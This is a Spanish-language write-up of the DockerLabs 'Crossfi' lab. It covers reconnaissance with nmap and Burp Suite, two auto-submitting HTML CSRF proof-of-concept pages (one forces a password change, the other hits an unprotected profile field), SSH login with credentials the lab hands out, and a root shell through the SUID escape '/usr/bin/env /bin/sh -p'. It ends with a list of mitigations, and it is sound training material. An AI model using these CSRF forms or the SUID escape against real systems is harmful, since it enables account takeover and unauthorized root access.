# Reporte de Práctica — Crossfi

**Plataforma:** DockerLabs
**Dificultad:** Medio
**Autor del laboratorio:** El Pingüino de Mario
**Categoría:** CSRF (Cross-Site Request Forgery)
**Herramientas utilizadas:** Nmap, Burp Suite, Nano, Firefox, SSH

---

## 1. Objetivo

Para esta práctica se utiliza el laboratorio **Crossfi**, una aplicación web ficticia de tipo *To-Do List* vulnerable a **Cross-Site Request Forgery (CSRF)**. El ejercicio está dividido en dos niveles progresivos: el primero centrado en la funcionalidad de **cambio de contraseña**, y el segundo en identificar, entre varios campos de un formulario de perfil, **cuál de ellos carece de protección CSRF**. El objetivo final es, tras explotar ambos niveles, obtener acceso **SSH** y escalar privilegios hasta conseguir acceso como **root**.

![Ficha del laboratorio Crossfi](../images/Crossfi/01-tarjeta-maquina-crossfi.png)

*Figura 1. Ficha de la práctica "Crossfi" en la plataforma, clasificada con dificultad **Medio** y publicada por El Pingüino de Mario.*

El propio laboratorio declara su objetivo de aprendizaje de forma explícita:

![Aprendizaje previsto del laboratorio](../images/Crossfi/02-aprendizaje-previsto.png)

*Figura 2. "Laboratorio para explotar la vulnerabilidad CSRF en dos niveles distintos, primero en la funcionalidad de cambio de contraseña y después en detectar el campo vulnerable donde no se incluye la cabecera CSRF."*

---

## 2. Despliegue del laboratorio

Se despliega la máquina vulnerable mediante el script de despliegue automático:

```bash
sudo bash auto_deploy.sh crossfi.tar
```

![Despliegue del contenedor Crossfi](../images/Crossfi/03-despliegue-maquina-dockerlabs.png)

*Figura 3. Despliegue del contenedor Docker del laboratorio Crossfi. La herramienta asigna la dirección **172.17.0.2** como IP de la máquina objetivo.*

---

## 3. Reconocimiento (Escaneo de puertos y servicios)

Se realiza un escaneo completo de puertos con Nmap:

```bash
sudo nmap -p- -sS -sC --min-rate 5000 -n -Pn -vvv 172.17.0.2
```

**Explicación de cada parámetro:**

| Parámetro | Función |
|---|---|
| `sudo` | Otorga privilegios de administrador para enviar paquetes crudos necesarios en el escaneo SYN. |
| `nmap` | Ejecutable de la herramienta de escaneo de red. |
| `-p-` | Revisa los **65,535 puertos TCP** (del 1 al 65535), en lugar de solo el top 1,000. |
| `-sS` | Escaneo SYN (*half-open*): envía SYN, espera SYN/ACK y corta sin completar el *handshake* TCP. |
| `-sC` | Ejecuta los scripts NSE por defecto (útil para banners, títulos HTTP y comprobaciones básicas). |
| `--min-rate 5000` | Pide a Nmap que intente mantener una tasa mínima de 5,000 paquetes por segundo. |
| `-n` | Desactiva la resolución DNS inversa para acelerar el escaneo. |
| `-Pn` | Omite el descubrimiento previo de host y asume que la IP está activa. |
| `-vvv` | Máxima verbosidad: imprime hallazgos y progreso mientras corre. |
| `172.17.0.2` | Dirección IP objetivo del contenedor. |

![Inicio del escaneo Nmap](../images/Crossfi/04-escaneo-nmap-inicio.png)

*Figura 4. Lanzamiento del escaneo contra **172.17.0.2**, con el host discovery desactivado (`-Pn`) y carga de 158 scripts NSE.*

![Resultado del escaneo Nmap](../images/Crossfi/05-resultado-nmap-puertos.png)

*Figura 5. Resultado del escaneo: el puerto **22/tcp** expone **OpenSSH 10.0p2** sobre Debian y el puerto **5000/tcp** expone un servidor **Werkzeug 3.1.3 (Python 3.13.5)** — el servidor de desarrollo de **Flask** — con el título HTTP **"Laboratorio CSRF"**.*

Como se observa, el servicio SSH está disponible en el puerto 22 y la aplicación web (el laboratorio CSRF) está alojada en el puerto **5000**.

---

## 4. Reconocimiento de la aplicación web

Al visitar `http://172.17.0.2:5000/login` se encuentra el formulario de inicio de sesión del laboratorio. Se registra una cuenta propia con las credenciales **Salva / salva**:

![Página de inicio de sesión de Crossfi](../images/Crossfi/06-pagina-login-csrf.png)

*Figura 6. Formulario de inicio de sesión de "Laboratorio CSRF", con opción de registro para el usuario `Salva`.*

Tras autenticarse, la aplicación muestra una sencilla **lista de tareas (To-Do List)**, sin contenido inicial:

![Panel de tareas vacío tras el registro](../images/Crossfi/07-panel-todo-list-vacio.png)

*Figura 7. Panel "Mis Tareas" recién creado, sin elementos registrados todavía.*

El verdadero punto de interés se encuentra en el **Panel de Control**, donde es posible cambiar la contraseña de la cuenta. La propia aplicación incluye una pista explícita:

![Panel de control con el formulario de cambio de contraseña](../images/Crossfi/08-panel-control-cambiar-password.png)

*Figura 8. El laboratorio advierte directamente: **"Este formulario es vulnerable a CSRF. ¡Intenta cambiar la contraseña desde una fuente externa!"***

---

## 5. Identificación de la vulnerabilidad — Nivel 1

Para confirmar la pista, se intercepta el tráfico con **Burp Suite** y se analiza cómo se envía la solicitud de cambio de contraseña al servidor:

![Historial de peticiones capturadas en Burp Suite](../images/Crossfi/09-burpsuite-historial-requests.png)

*Figura 9. Historial de peticiones interceptadas, donde se observa la solicitud **`POST /change-password`** inmediatamente antes de un **`GET /dashboard`**.*

![Petición POST /change-password interceptada](../images/Crossfi/10-burpsuite-request-change-password.png)

*Figura 10. Petición `POST /change-password` capturada en Burp Suite. El cuerpo de la solicitud contiene únicamente el parámetro **`new_password`**, sin ningún token, cabecera o mecanismo anti-CSRF asociado, ni verificación de la contraseña actual.*

Del análisis de la petición se extraen dos datos clave para la explotación:

- **Endpoint:** `POST /change-password`
- **Parámetro:** `new_password`

---

## 6. Explotación — Nivel 1

### 6.1 Creación del PoC de cambio de contraseña

Con el endpoint y el parámetro identificados, se construye una página HTML de **Prueba de Concepto (PoC)** que envía automáticamente una solicitud `POST` falsificada al cargarse:

```bash
nano poc.html
```

```html
<html>
  <body>
    <form action="http://172.17.0.2:5000/change-password" method="POST">
      <input type="hidden" name="new_password" value="PatoCuack" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

**Cómo funciona el payload:**

- El código **replica la petición legítima de cambio de contraseña** y fuerza al navegador a enviarla solo, aprovechando que el servidor en `172.17.0.2:5000` no exige pruebas de que la acción se originó dentro del propio panel autenticado.
- **`<form action="http://172.17.0.2:5000/change-password" method="POST">`**: apunta exactamente al *endpoint* y método HTTP que espera el formulario de "Cambiar Contraseña" del laboratorio.
- **`<input type="hidden" name="new_password" value="PatoCuack" />`**: oculta el campo al usuario y precarga el valor que se enviará en el cuerpo del `POST`.
- **`document.forms[0].submit();`**: ejecuta el envío de forma automática al cargar la página, eliminando la necesidad de que la víctima pulse "Actualizar Contraseña".

**Por qué el servidor acepta el ataque:**

- **Envío automático de credenciales:** si la víctima tiene sesión activa en `http://172.17.0.2:5000`, el navegador adjunta automáticamente las cookies de sesión en peticiones hacia ese origen (algo habitual en entornos HTTP de laboratorio sin restricciones estrictas de `SameSite` o `Secure`).
- **Ausencia de token anti-CSRF:** el *backend* procesa el `POST /change-password` sin comprobar un token aleatorio ligado a la sesión, ni pedir la contraseña actual.
- **Sin validación de origen:** no se bloquea ni rechaza la petición cuando `Origin` o `Referer` pertenecen a una fuente externa.

> **Nota:** esta PoC depende del nombre exacto del parámetro. Si el formulario real usara otro `name` (por ejemplo `password` en vez de `new_password`) o exigiera `current_password`, el ataque fallaría.

![Código del PoC de CSRF para el nivel 1](../images/Crossfi/11-codigo-poc-nivel1.png)

*Figura 11. Contenido del archivo `poc.html`, editado en Nano, con el formulario y el script de autoenvío.*

### 6.2 Ejecución del PoC

Se abre el archivo directamente con Firefox, simulando la visita de la víctima:

```bash
firefox poc.html
```

![Ejecución del archivo PoC desde la terminal](../images/Crossfi/12-ejecucion-firefox-poc-nivel1.png)

*Figura 12. Lanzamiento de `poc.html` desde la terminal con Firefox.*

Al cargarse la página, la contraseña de la víctima se modifica de forma silenciosa y el laboratorio confirma la explotación exitosa, entregando las credenciales para el siguiente nivel:

![Mensaje de felicidades y credenciales del nivel 1](../images/Crossfi/13-mensaje-felicidades-nivel1.png)

*Figura 13. Mensaje de éxito del laboratorio: **"¡Enhorabuena! Has explotado la vulnerabilidad CSRF."** Como recompensa, se revelan las credenciales para el Nivel 2: usuario **`pinguinito`**, contraseña **`pinguinitojeje`**.*

Se valida el resultado cerrando la sesión actual e iniciando sesión nuevamente, confirmando que la cuenta y sus datos se conservan:

![Pantalla de inicio de sesión tras la prueba de cambio de contraseña](../images/Crossfi/14-login-nuevas-credenciales.png)

*Figura 14. Pantalla de inicio de sesión tras cerrar sesión, lista para validar el cambio de contraseña realizado mediante CSRF.*

![Lista de tareas con una tarea de ejemplo tras iniciar sesión](../images/Crossfi/15-todo-list-con-tarea.png)

*Figura 15. Panel "Mis Tareas" con una tarea de ejemplo ("Hacer la cena"), confirmando que la sesión y los datos de la cuenta se mantienen intactos.*

Al acceder al **Nivel 2**, el navegador solicita autenticación HTTP básica con las credenciales obtenidas:

![Prompt de autenticación HTTP para acceder al nivel 2](../images/Crossfi/16-prompt-autenticacion-http-ssh.png)

*Figura 16. Prompt de autenticación HTTP solicitando usuario y contraseña para acceder al contenido del Nivel 2.*

---

## 7. Identificación de la vulnerabilidad — Nivel 2

El segundo nivel presenta un **Perfil de Usuario** con varios campos editables (Nombre Completo, Edad, Profesión, Ciudad y Biografía). La aplicación advierte que todos los campos están protegidos con token CSRF **excepto uno**, y el objetivo es identificarlo:

![Panel del nivel 2 con la pista de campos protegidos](../images/Crossfi/17-panel-nivel2-csrf.png)

*Figura 17. Mensaje del Nivel 2: **"Todos los campos están protegidos con tokens CSRF excepto uno, encuentra el vulnerable para acceder al acceso por SSH."***

Se rellenan todos los campos del formulario para observar su comportamiento:

![Formulario de perfil de usuario completado](../images/Crossfi/18-formulario-perfil-usuario-nivel2.png)

*Figura 18. Formulario "Perfil de Usuario" completado con datos de prueba en los cinco campos disponibles.*

Analizando con **Burp Suite** el historial de peticiones generadas al actualizar cada campo:

![Historial de peticiones del nivel 2 en Burp Suite](../images/Crossfi/19-burpsuite-historial-nivel2.png)

*Figura 19. Historial de peticiones: cada actualización de campo genera un `POST` (`/update-nombre`, `/update-edad`, `/update-profesion`, `/update-ciudad`, `/update-biografia`) seguido de un `GET /csrf-level2`.*

Se inspecciona en detalle la petición correspondiente a la actualización de la biografía:

![Petición POST a /update-biografia sin token CSRF](../images/Crossfi/20-burpsuite-request-biografia.png)

*Figura 20. Petición `POST /update-biografia`, cuyo cuerpo contiene únicamente **`biografia=Esto+es+una+prueba+de+seguridad`**, sin ningún parámetro de token CSRF — a diferencia de los demás campos, que sí lo incluyen.*

El análisis confirma que **`biografía` es el único campo que no incluye un token CSRF** en su petición, por lo que es el vector elegido para continuar con la explotación.

---

## 8. Explotación — Nivel 2

### 8.1 Creación del PoC de actualización de biografía

Se recopila la información necesaria para el nuevo ataque:

- **Endpoint:** `POST /update-biografia`
- **Parámetro:** `biografia=Esto+es+una+prueba+de+seguridad`

Se crea el archivo del PoC con un editor de texto en la terminal:

```bash
nano nivel2.html
```

![Creación del archivo HTML del PoC para el nivel 2](../images/Crossfi/21-nano-creacion-nivel2-html.png)

*Figura 21. Apertura de Nano para crear el archivo `nivel2.html`.*

```html
<html>
  <body>
    <form action="http://172.17.0.2:5000/update-biografia" method="POST">
      <input type="hidden" name="biografia" value="Esto+es+una+prueba+de+seguridad" />
    </form>
    <script>
      document.forms[0].submit();
    </script>
  </body>
</html>
```

![Código final del PoC para la explotación del nivel 2](../images/Crossfi/22-codigo-poc-nivel2.png)

*Figura 22. Contenido final de `nivel2.html`: mismo patrón de ataque que en el Nivel 1, apuntando ahora al campo de biografía.*

### 8.2 Ejecución y resultado

Se abre el archivo de la misma manera que en el nivel anterior:

```bash
firefox nivel2.html
```

![Ejecución del PoC del nivel 2 desde la terminal](../images/Crossfi/23-ejecucion-firefox-poc-nivel2.png)

*Figura 23. Lanzamiento de `nivel2.html` desde la terminal con Firefox.*

Al ejecutarse, el laboratorio confirma la explotación exitosa de la vulnerabilidad en el campo de biografía y entrega las credenciales de acceso SSH:

![Mensaje de confirmación de la explotación CSRF en el nivel 2](../images/Crossfi/24-mensaje-csrf-nivel2-explotado.png)

*Figura 24. Mensaje de éxito del laboratorio: **"¡Enhorabuena! Has encontrado y explotado la vulnerabilidad CSRF en el campo de biografía."** Como recompensa, se revela el acceso SSH: usuario **`balulero`**, contraseña **`balulei`**.*

---

## 9. Acceso inicial por SSH

Con las credenciales obtenidas, se inicia sesión directamente por SSH:

```bash
ssh balulero@172.17.0.2
```

![Conexión SSH exitosa con el usuario balulero](../images/Crossfi/25-conexion-ssh-balulero.png)

*Figura 25. Primer inicio de sesión SSH como `balulero`, aceptando la huella del host y autenticando con la contraseña `balulei`.*

---

## 10. Escalada de privilegios

Para identificar posibles vías de escalada de privilegios se recurre a la búsqueda de binarios con el bit **SUID** activado:

```bash
find / -perm -4000 2>/dev/null
```

**Desglose del comando:**

| Parte | Qué significa |
|---|---|
| `find` | Utilidad para buscar archivos y directorios según criterios (nombre, permisos, tamaño, etc.). |
| `/` | Ruta inicial de búsqueda: la raíz del sistema, por lo que recorre todo el árbol de directorios. |
| `-perm` | Filtra los resultados por permisos. |
| `-4000` | El prefijo `-` exige que **al menos** los bits indicados estén activos. `4000` (en octal) corresponde al bit **SUID**. |
| `2>/dev/null` | Redirige stderr (descriptor 2, mensajes de error como *Permission denied*) hacia `/dev/null`, para no ensuciar la salida. |

![Búsqueda de binarios con bit SUID](../images/Crossfi/26-busqueda-binarios-suid.png)

*Figura 26. Entre los binarios con SUID destaca **`/usr/bin/env`**, el "elefante en la habitación": un binario utilitario que no debería requerir privilegios elevados para funcionar.*

**Por qué es peligroso que `/usr/bin/env` tenga SUID:**

- **Ejecución arbitraria de binarios como root:** la función principal de `env` es lanzar otro comando con un entorno modificado. Si corre con SUID root, el programa hijo también hereda el UID efectivo 0 (a menos que el propio binario descarte privilegios).
- **Violación del principio de mínimo privilegio:** `env` no necesita privilegios elevados para funcionar en un sistema operativo normal.
- **Superficie de abuso conocida:** en entornos de laboratorio (documentados en bases como **GTFOBins**), binarios utilitarios con SUID suelen ser rutas directas para obtener una shell con privilegios elevados.
- **Riesgo de persistencia o modificación del sistema:** una vez obtenido root, un atacante puede leer secretos, modificar cron/servicios, alterar usuarios o escapar del aislamiento si el contenedor está mal configurado.

Se ejecuta entonces:

```bash
/usr/bin/env /bin/sh -p
```

**Por qué ocurre esto, paso a paso:**

- **`/usr/bin/env` con SUID:** al ejecutar `env`, el kernel eleva el **UID efectivo** (`euid`) del proceso al propietario del archivo (root, en esta configuración insegura del laboratorio).
- **`/bin/sh` como comando hijo:** `env` lanza el binario indicado heredando ese contexto de ejecución elevado.
- **La bandera `-p` (*privileged mode*):** muchos shells POSIX/Bourne (como `dash` o `sh` en modo privilegiado) **no descartan** el `euid`/`egid` elevado al iniciarse cuando se les pasa `-p`. Sin esta bandera, ciertos shells o configuraciones pueden rebajar los privilegios al UID real (`ruid`) del usuario que invocó el comando.

**Condiciones necesarias para que funcione:**

- El binario `/usr/bin/env` debe tener como propietario a `root` y el bit SUID activo (`-rws...`), tal como se observó en la salida de `find`.
- El contenedor o kernel no debe bloquear SUID (por ejemplo, mediante un montaje `nosuid` o políticas de seguridad restrictivas como AppArmor/SELinux).

![Escalada de privilegios a root](../images/Crossfi/27-escalada-privilegios-root.png)

*Figura 27. Tras ejecutar el comando, `whoami` confirma acceso como **root**, completando la escalada de privilegios sobre la máquina.*

---

## 11. Resultado

Se logró comprometer por completo la máquina objetivo siguiendo la siguiente cadena de ataque:

1. **Reconocimiento** con Nmap → SSH (22) y aplicación Flask/Werkzeug (5000).
2. **Registro** de una cuenta propia y localización del formulario de cambio de contraseña, señalado por el propio laboratorio como vulnerable a CSRF.
3. **Identificación de la vulnerabilidad (Nivel 1)**: mediante Burp Suite se confirma que `POST /change-password` no usa token CSRF ni valida la contraseña actual.
4. **Explotación CSRF (Nivel 1)**: página HTML de autoenvío que cambia la contraseña de la víctima, obteniendo las credenciales `pinguinito` / `pinguinitojeje`.
5. **Identificación de la vulnerabilidad (Nivel 2)**: de cinco campos del perfil de usuario, Burp Suite revela que únicamente `biografia` carece de token CSRF.
6. **Explotación CSRF (Nivel 2)**: página HTML de autoenvío que modifica el campo de biografía, obteniendo las credenciales SSH `balulero` / `balulei`.
7. **Acceso SSH** con las credenciales obtenidas como recompensa del laboratorio.
8. **Escalada de privilegios a root** aprovechando el bit SUID sobre `/usr/bin/env`.

## 12. Conclusión

Esta práctica ilustra de forma muy didáctica cómo una protección CSRF **incompleta** es tan explotable como su ausencia total: basta con que **un solo campo** o **un solo endpoint** quede sin token para comprometer toda la cuenta, incluso cuando el resto del formulario está correctamente protegido. Además, se evidencia nuevamente el riesgo de los binarios con permisos **SUID** mal configurados como vector final de escalada a root. Como medidas de mitigación se recomienda:

- Implementar **tokens CSRF** en **todos** los formularios y endpoints que modifiquen estado (cambio de contraseña, actualización de perfil, etc.), validando el token en el servidor antes de procesar la solicitud — sin excepciones por campo.
- Solicitar la **contraseña actual** (reautenticación) antes de permitir cambios de contraseña u otros datos sensibles.
- Validar las cabeceras **`Origin`** y **`Referer`** en el servidor, rechazando solicitudes que no provengan del propio dominio de la aplicación.
- Configurar cookies de sesión con los atributos **`SameSite=Strict`** (o `Lax`) y **`Secure`**, para limitar el envío automático de cookies en peticiones de origen cruzado.
- Auditar periódicamente los binarios con permisos **SUID** en el sistema (`find / -perm -4000`) y eliminar dicho permiso de aquellos que no lo requieran para su funcionamiento legítimo, contrastando contra referencias como GTFOBins.
- Aplicar el principio de **mínimo privilegio** a nivel de sistema operativo, evitando que cuentas de bajo privilegio puedan alcanzar una shell con privilegios heredados a través de utilidades como `env`, `find`, `vim`, entre otras conocidas por técnicas de *GTFOBins*.

---

*Reporte elaborado como parte de la práctica "Crossfi" (Medio).*
